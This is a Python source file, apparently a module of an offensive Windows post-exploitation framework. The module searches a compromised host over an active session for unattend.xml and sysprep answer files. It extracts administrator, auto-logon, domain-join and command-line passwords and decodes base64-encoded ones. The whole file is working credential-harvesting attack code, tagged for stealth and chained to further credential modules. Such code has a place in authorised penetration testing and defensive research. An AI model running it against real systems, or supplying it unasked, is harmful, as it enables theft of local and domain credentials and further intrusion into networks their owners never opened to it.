"""
winxploit.modules.credential.file.unattend - Unattend.xml Credential Finder
=============================================================================

Searches for and parses Windows unattended installation answer files
(unattend.xml, sysprep.xml, autounattend.xml) that may contain plaintext
or base64-encoded credentials.

**Mechanism**: During Windows deployment with MDT, SCCM, WDS, or manual
sysprep, administrators configure answer files that automate the
installation process.  These files commonly contain:

  - Local administrator passwords (``<AdministratorPassword>``)
  - Auto-logon credentials (``<AutoLogon>`` section)
  - Domain join credentials (``<Identification>`` section)
  - Run-once command credentials

Passwords in these files are either plaintext or base64-encoded with
a well-known suffix (``Password`` in the encoding scheme).

Common file locations:
  - ``C:\\Windows\\Panther\\unattend.xml``
  - ``C:\\Windows\\Panther\\Unattend\\unattend.xml``
  - ``C:\\Windows\\System32\\Sysprep\\sysprep.xml``
  - ``C:\\Windows\\System32\\Sysprep\\unattend.xml``
  - ``C:\\Unattend\\unattend.xml``
  - ``C:\\unattend.xml``
  - ``C:\\autounattend.xml``

Affected OS: All Windows versions.

MITRE ATT&CK: T1552.001 (Unsecured Credentials: Credentials in Files)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import base64
import logging
import re
from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    CheckResult,
    CredentialInfo,
    ModuleResult,
)
from winxploit.utils.locale import sanitize_command_arg

logger = logging.getLogger(__name__)

# ---------------------------------------------------------------------------
# Default search paths for unattended installation files
# ---------------------------------------------------------------------------

_DEFAULT_SEARCH_PATHS = [
    r"C:\Windows\Panther\unattend.xml",
    r"C:\Windows\Panther\Unattend\unattend.xml",
    r"C:\Windows\Panther\Unattend.xml",
    r"C:\Windows\Panther\autounattend.xml",
    r"C:\Windows\System32\Sysprep\sysprep.xml",
    r"C:\Windows\System32\Sysprep\unattend.xml",
    r"C:\Windows\System32\Sysprep\Panther\unattend.xml",
    r"C:\Unattend\unattend.xml",
    r"C:\unattend.xml",
    r"C:\autounattend.xml",
    r"C:\Windows\system32\sysprep\sysprep.inf",
    r"C:\Windows\Panther\setupinfo",
    r"C:\Windows\Panther\setupinfo.log",
]

# XML elements that commonly contain credentials
_CREDENTIAL_ELEMENTS = [
    "AdministratorPassword",
    "Password",
    "AutoLogon",
    "Credentials",
    "Username",
    "Domain",
    "PlainText",
    "Value",
]

# Regex patterns for extracting credential data from XML
_PASSWORD_PATTERN = re.compile(
    r"<Password>\s*<Value>([^<]+)</Value>\s*"
    r"(?:<PlainText>(true|false)</PlainText>)?\s*</Password>",
    re.IGNORECASE | re.DOTALL,
)

_ADMIN_PASSWORD_PATTERN = re.compile(
    r"<AdministratorPassword>\s*<Value>([^<]+)</Value>\s*"
    r"(?:<PlainText>(true|false)</PlainText>)?\s*</AdministratorPassword>",
    re.IGNORECASE | re.DOTALL,
)

_AUTOLOGON_PATTERN = re.compile(
    r"<AutoLogon>\s*(.*?)\s*</AutoLogon>",
    re.IGNORECASE | re.DOTALL,
)

_USERNAME_PATTERN = re.compile(
    r"<Username>([^<]+)</Username>",
    re.IGNORECASE,
)

_DOMAIN_PATTERN = re.compile(
    r"<Domain>([^<]+)</Domain>",
    re.IGNORECASE,
)

_VALUE_PATTERN = re.compile(
    r"<Value>([^<]+)</Value>",
    re.IGNORECASE,
)

_PLAINTEXT_PATTERN = re.compile(
    r"<PlainText>(true|false)</PlainText>",
    re.IGNORECASE,
)

# Domain join credential patterns
_JOIN_DOMAIN_PATTERN = re.compile(
    r"<Identification>\s*(.*?)\s*</Identification>",
    re.IGNORECASE | re.DOTALL,
)

_JOIN_DOMAIN_NAME_PATTERN = re.compile(
    r"<JoinDomain>([^<]+)</JoinDomain>",
    re.IGNORECASE,
)

# RunSynchronous command patterns (may contain credentials in commands)
_RUN_SYNC_PATTERN = re.compile(
    r"<RunSynchronousCommand[^>]*>\s*(.*?)\s*</RunSynchronousCommand>",
    re.IGNORECASE | re.DOTALL,
)

_PATH_PATTERN = re.compile(
    r"<Path>([^<]+)</Path>",
    re.IGNORECASE,
)


class UnattendModule(BaseModule):
    """Find and parse unattend.xml / sysprep.xml for plaintext credentials.

    Searches well-known Windows deployment file locations for unattended
    installation answer files.  Parses the XML content to extract:

    - Administrator passwords (plaintext or base64-encoded)
    - Auto-logon credentials (username, domain, password)
    - Domain join credentials
    - RunSynchronous commands that may embed passwords

    Passwords marked as ``<PlainText>false</PlainText>`` are base64-decoded
    using the standard Windows encoding scheme (the decoded value has
    the string ``Password`` appended before encoding).

    This is a read-only module with minimal OPSEC footprint -- it only
    reads files that are already on disk.
    """

    # -- Module metadata ---------------------------------------------------

    name = "credential/file/unattend"
    description = (
        "Find and parse unattend.xml, sysprep.xml, and similar deployment "
        "files for plaintext or base64-encoded credentials"
    )
    authors = ["Hackchive Labs"]
    references = [
        "https://attack.mitre.org/techniques/T1552/001/",
        "https://docs.microsoft.com/en-us/windows-hardware/manufacture/"
        "desktop/automate-windows-setup",
        "https://pentestlab.blog/2017/04/19/stored-credentials/",
    ]
    mitre_attack = ["T1552.001"]
    target_os = ["Windows"]
    required_privileges: list[str] = []
    required_access = RequiredAccess.LOCAL_SHELL
    opsec_rating = OpsecRating.STEALTH
    opsec_artifacts = [
        "File system reads of deployment configuration files (very low noise)",
    ]
    reliability = Reliability.STABLE
    cleanup_supported = False

    # -- Options -----------------------------------------------------------

    def _register_options(self) -> None:
        """Register configurable options."""
        self.register_option(
            name="SESSION",
            description="Active session ID to the target host",
            option_type=OptionType.INTEGER,
            required=True,
        )
        self.register_option(
            name="SEARCH_PATHS",
            description=(
                "Comma-separated list of file paths to check "
                "(default: standard deployment locations)"
            ),
            option_type=OptionType.STRING,
            required=False,
            default=None,
        )
        self.register_option(
            name="DEEP_SEARCH",
            description=(
                "Also search for unattend files recursively in "
                "C:\\Windows\\Panther and C:\\Windows\\System32\\Sysprep"
            ),
            option_type=OptionType.BOOLEAN,
            required=False,
            default=False,
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Check if any unattend/sysprep files exist on the target.

        Performs a quick existence check on the most common file locations
        without reading their contents.
        """
        try:
            found_files: list[str] = []

            for path in _DEFAULT_SEARCH_PATHS[:6]:  # Quick check subset
                stdout, _, rc = await self._exec(
                    session, f'if exist "{path}" echo FOUND',
                )
                if rc == 0 and stdout and "FOUND" in stdout:
                    found_files.append(path)

            if found_files:
                return CheckResult.likely_vulnerable(
                    confidence=0.80,
                    details=(
                        f"Found {len(found_files)} deployment file(s): "
                        f"{', '.join(found_files)}"
                    ),
                )

            return CheckResult.not_vulnerable(
                details="No unattend/sysprep files found in common locations",
            )

        except Exception as exc:
            return CheckResult.not_vulnerable(
                details=f"Check failed: {exc}",
            )

    async def run(self, session: Any) -> ModuleResult:
        """Search for and parse unattended installation files.

        Workflow:
            1. Build the list of file paths to check.
            2. Check existence of each file on the target.
            3. Read and parse each found file for credentials.
            4. Decode base64 passwords where applicable.
            5. Report all extracted credentials.

        Returns:
            ModuleResult with any discovered credentials.
        """
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        credentials: list[CredentialInfo] = []
        structured: dict[str, Any] = {}

        output_lines.append("[*] Unattend.xml Credential Finder - Starting")
        output_lines.append(f"[*] Target: {session.host}")

        try:
            # Build search path list
            search_paths = self._build_search_paths()
            output_lines.append(
                f"[*] Checking {len(search_paths)} file location(s)"
            )

            # Deep search if enabled
            if self.get_option("DEEP_SEARCH"):
                additional = await self._deep_search(session, output_lines)
                search_paths.extend(additional)
                output_lines.append(
                    f"[*] Deep search found {len(additional)} additional file(s)"
                )

            # Check each path and read contents
            found_files: list[dict[str, Any]] = []

            for path in search_paths:
                try:
                    safe_path = sanitize_command_arg(path)
                except ValueError:
                    output_lines.append(f"[-] Skipping unsafe path: {path}")
                    continue
                stdout, _, rc = await self._exec(
                    session, f'type "{safe_path}" 2>nul',
                )
                if rc == 0 and stdout and stdout.strip():
                    output_lines.append(f"[+] Found: {path}")

                    # Parse the file content
                    file_creds = self._parse_unattend_content(
                        stdout, path, output_lines,
                    )

                    found_files.append({
                        "path": path,
                        "size": len(stdout),
                        "credentials_found": len(file_creds),
                    })

                    for cred in file_creds:
                        credentials.append(
                            CredentialInfo(
                                cred_type="plaintext",
                                domain=cred.get("domain", "."),
                                username=cred.get("username", ""),
                                value=cred.get("password", ""),
                                source=f"Unattend file: {path}",
                            )
                        )

            structured["files_checked"] = len(search_paths)
            structured["files_found"] = found_files
            structured["credentials_count"] = len(credentials)

            # Summary
            output_lines.append("")
            output_lines.append("=" * 50)
            output_lines.append("  UNATTEND CREDENTIAL SEARCH RESULTS")
            output_lines.append("=" * 50)
            output_lines.append(
                f"  Files checked:     {len(search_paths)}"
            )
            output_lines.append(
                f"  Files found:       {len(found_files)}"
            )
            output_lines.append(
                f"  Credentials found: {len(credentials)}"
            )

            if credentials:
                output_lines.append("")
                output_lines.append("  Extracted Credentials:")
                output_lines.append("  " + "-" * 48)
                for cred in credentials:
                    output_lines.append(
                        f"    {cred.domain}\\{cred.username}: {cred.value}"
                        f" (from {cred.source})"
                    )

            output_lines.append("=" * 50)

            end_time = datetime.now(UTC)
            return ModuleResult.ok(
                output="\n".join(output_lines),
                structured_data=structured,
                credentials_found=credentials,
                mitre_techniques_used=["T1552.001"],
                next_recommended=[
                    "credential/file/gpp",
                    "credential/registry/autologon",
                ],
                start_time=start_time,
                end_time=end_time,
            )

        except Exception as exc:
            return ModuleResult.failure(
                error=f"Unattend search failed: {exc}",
                output="\n".join(output_lines),
            )

    async def cleanup(self, session: Any) -> bool:
        """No cleanup needed -- this module only reads existing files."""
        return True

    # ======================================================================
    # Search path construction
    # ======================================================================

    def _build_search_paths(self) -> list[str]:
        """Build the list of file paths to search.

        Uses the SEARCH_PATHS option if provided, otherwise falls back
        to the default well-known locations.

        Returns:
            Deduplicated list of file paths to check.
        """
        custom_paths = self.get_option("SEARCH_PATHS")
        if custom_paths:
            raw_paths = [p.strip() for p in custom_paths.split(",") if p.strip()]
            paths = []
            for p in raw_paths:
                try:
                    sanitize_command_arg(p)
                    paths.append(p)
                except ValueError:
                    logger.warning("Skipping unsafe search path: %r", p)
        else:
            paths = list(_DEFAULT_SEARCH_PATHS)

        # Deduplicate while preserving order
        seen: set[str] = set()
        unique: list[str] = []
        for p in paths:
            normalized = p.lower().replace("/", "\\")
            if normalized not in seen:
                seen.add(normalized)
                unique.append(p)

        return unique

    async def _deep_search(
        self,
        session: Any,
        output_lines: list[str],
    ) -> list[str]:
        """Perform recursive search for unattend-like files.

        Searches ``C:\\Windows\\Panther`` and ``C:\\Windows\\System32\\Sysprep``
        recursively for XML and INF files that might contain credentials.

        Returns:
            List of additional file paths found.
        """
        additional: list[str] = []
        search_dirs = [
            r"C:\Windows\Panther",
            r"C:\Windows\System32\Sysprep",
        ]
        file_patterns = ["*.xml", "*.inf", "*.ini"]

        for search_dir in search_dirs:
            for pattern in file_patterns:
                stdout, _, rc = await self._exec(
                    session,
                    f'dir /b /s "{search_dir}\\{pattern}" 2>nul',
                )
                if rc == 0 and stdout:
                    for line in stdout.splitlines():
                        path = line.strip()
                        if path and path.lower() not in [
                            p.lower() for p in _DEFAULT_SEARCH_PATHS
                        ]:
                            additional.append(path)

        return additional

    # ======================================================================
    # XML parsing
    # ======================================================================

    def _parse_unattend_content(
        self,
        content: str,
        file_path: str,
        output_lines: list[str],
    ) -> list[dict[str, str]]:
        """Parse an unattend/sysprep file for credential information.

        Extracts credentials from multiple XML sections:
        - AdministratorPassword
        - AutoLogon
        - Domain join (Identification)
        - RunSynchronous commands

        Args:
            content:      File content as a string.
            file_path:    Source file path (for reporting).
            output_lines: Output accumulator.

        Returns:
            List of credential dictionaries.
        """
        credentials: list[dict[str, str]] = []

        # 1. Administrator passwords
        admin_creds = self._extract_admin_password(content)
        if admin_creds:
            output_lines.append(
                f"    [+] Found AdministratorPassword in {file_path}"
            )
            credentials.extend(admin_creds)

        # 2. AutoLogon credentials
        autologon_creds = self._extract_autologon(content)
        if autologon_creds:
            output_lines.append(
                f"    [+] Found AutoLogon credentials in {file_path}"
            )
            credentials.extend(autologon_creds)

        # 3. Domain join credentials
        join_creds = self._extract_domain_join(content)
        if join_creds:
            output_lines.append(
                f"    [+] Found domain join credentials in {file_path}"
            )
            credentials.extend(join_creds)

        # 4. Generic password elements
        generic_creds = self._extract_generic_passwords(content)
        if generic_creds:
            output_lines.append(
                f"    [+] Found {len(generic_creds)} additional "
                f"password element(s) in {file_path}"
            )
            credentials.extend(generic_creds)

        # 5. RunSynchronous commands with embedded credentials
        cmd_creds = self._extract_command_credentials(content)
        if cmd_creds:
            output_lines.append(
                f"    [+] Found credentials in commands in {file_path}"
            )
            credentials.extend(cmd_creds)

        return credentials

    def _extract_admin_password(
        self, content: str,
    ) -> list[dict[str, str]]:
        """Extract AdministratorPassword from XML content."""
        credentials: list[dict[str, str]] = []

        for match in _ADMIN_PASSWORD_PATTERN.finditer(content):
            value = match.group(1).strip()
            is_plaintext_str = match.group(2)
            is_plaintext = (
                is_plaintext_str and is_plaintext_str.lower() == "true"
            )

            password = self._decode_password(value, is_plaintext)
            if password:
                credentials.append({
                    "username": "Administrator",
                    "password": password,
                    "domain": ".",
                    "source": "AdministratorPassword",
                })

        return credentials

    def _extract_autologon(
        self, content: str,
    ) -> list[dict[str, str]]:
        """Extract AutoLogon credentials from XML content."""
        credentials: list[dict[str, str]] = []

        for match in _AUTOLOGON_PATTERN.finditer(content):
            section = match.group(1)

            username = ""
            domain = "."
            password = ""

            # Extract username
            um = _USERNAME_PATTERN.search(section)
            if um:
                username = um.group(1).strip()

            # Extract domain
            dm = _DOMAIN_PATTERN.search(section)
            if dm:
                domain = dm.group(1).strip()

            # Extract password
            pm = _PASSWORD_PATTERN.search(section)
            if pm:
                value = pm.group(1).strip()
                is_plaintext_str = pm.group(2)
                is_plaintext = (
                    is_plaintext_str
                    and is_plaintext_str.lower() == "true"
                )
                password = self._decode_password(value, is_plaintext)

            if password and username:
                credentials.append({
                    "username": username,
                    "password": password,
                    "domain": domain,
                    "source": "AutoLogon",
                })

        return credentials

    def _extract_domain_join(
        self, content: str,
    ) -> list[dict[str, str]]:
        """Extract domain join credentials from XML content."""
        credentials: list[dict[str, str]] = []

        for match in _JOIN_DOMAIN_PATTERN.finditer(content):
            section = match.group(1)

            username = ""
            domain = "."
            password = ""

            # Extract join domain name
            jd = _JOIN_DOMAIN_NAME_PATTERN.search(section)
            if jd:
                domain = jd.group(1).strip()

            # Look for Credentials subsection
            cred_match = re.search(
                r"<Credentials>\s*(.*?)\s*</Credentials>",
                section,
                re.IGNORECASE | re.DOTALL,
            )
            if cred_match:
                cred_section = cred_match.group(1)

                um = _USERNAME_PATTERN.search(cred_section)
                if um:
                    username = um.group(1).strip()

                dm = _DOMAIN_PATTERN.search(cred_section)
                if dm:
                    domain = dm.group(1).strip()

                pm = _PASSWORD_PATTERN.search(cred_section)
                if pm:
                    value = pm.group(1).strip()
                    is_plaintext_str = pm.group(2)
                    is_plaintext = (
                        is_plaintext_str
                        and is_plaintext_str.lower() == "true"
                    )
                    password = self._decode_password(value, is_plaintext)

            if password and username:
                credentials.append({
                    "username": username,
                    "password": password,
                    "domain": domain,
                    "source": "DomainJoin",
                })

        return credentials

    def _extract_generic_passwords(
        self, content: str,
    ) -> list[dict[str, str]]:
        """Extract generic Password elements not captured above."""
        credentials: list[dict[str, str]] = []
        seen_values: set[str] = set()

        for match in _PASSWORD_PATTERN.finditer(content):
            value = match.group(1).strip()
            if value in seen_values:
                continue
            seen_values.add(value)

            is_plaintext_str = match.group(2)
            is_plaintext = (
                is_plaintext_str and is_plaintext_str.lower() == "true"
            )
            password = self._decode_password(value, is_plaintext)

            if password:
                # Try to find associated username nearby
                start_pos = max(0, match.start() - 500)
                context = content[start_pos:match.start()]

                username = ""
                um = _USERNAME_PATTERN.search(context)
                if um:
                    username = um.group(1).strip()

                domain = "."
                dm = _DOMAIN_PATTERN.search(context)
                if dm:
                    domain = dm.group(1).strip()

                credentials.append({
                    "username": username or "(unknown)",
                    "password": password,
                    "domain": domain,
                    "source": "GenericPassword",
                })

        return credentials

    @staticmethod
    def _extract_command_credentials(
        content: str,
    ) -> list[dict[str, str]]:
        """Search RunSynchronous commands for embedded credentials.

        Looks for common patterns like ``/password:`` and ``-p`` in
        command paths.
        """
        credentials: list[dict[str, str]] = []

        cred_patterns = [
            re.compile(
                r'/password[=:]"?([^\s"<]+)"?', re.IGNORECASE,
            ),
            re.compile(
                r'/pwd[=:]"?([^\s"<]+)"?', re.IGNORECASE,
            ),
            re.compile(
                r'-p\s+"?([^\s"<]+)"?',
            ),
            re.compile(
                r'net\s+user\s+(\S+)\s+(\S+)',
                re.IGNORECASE,
            ),
        ]

        for match in _RUN_SYNC_PATTERN.finditer(content):
            command_section = match.group(1)
            pm = _PATH_PATTERN.search(command_section)
            if not pm:
                continue

            command_line = pm.group(1)

            for pattern in cred_patterns:
                cred_match = pattern.search(command_line)
                if cred_match:
                    if pattern.groups == 2:
                        # net user pattern
                        credentials.append({
                            "username": cred_match.group(1),
                            "password": cred_match.group(2),
                            "domain": ".",
                            "source": "RunSynchronousCommand",
                        })
                    else:
                        credentials.append({
                            "username": "(from command)",
                            "password": cred_match.group(1),
                            "domain": ".",
                            "source": "RunSynchronousCommand",
                        })

        return credentials

    @staticmethod
    def _decode_password(
        value: str, is_plaintext: bool | None,
    ) -> str:
        """Decode a password value from unattend XML.

        If ``PlainText`` is ``true`` or not specified, the value is used
        as-is.  If ``PlainText`` is ``false``, the value is base64-decoded
        and the trailing ``Password`` suffix (which Windows appends before
        encoding) is removed.

        Args:
            value:        The raw password value from XML.
            is_plaintext: Whether the value is plaintext (True/False/None).

        Returns:
            Decoded password string.
        """
        if not value:
            return ""

        if is_plaintext is True or is_plaintext is None:
            return value

        # base64-encoded password
        try:
            decoded_bytes = base64.b64decode(value)
            decoded_str = decoded_bytes.decode("utf-16-le", errors="replace")

            # Windows appends "Password" before base64 encoding
            if decoded_str.endswith("Password"):
                decoded_str = decoded_str[: -len("Password")]

            return decoded_str.strip("\x00")
        except Exception:
            # If decoding fails, return the raw value
            return value

    # ======================================================================
    # Utility
    # ======================================================================

    async def _exec(
        self, session: Any, command: str,
    ) -> tuple[str, str, int]:
        """Execute a command and return (stdout, stderr, return_code)."""
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)
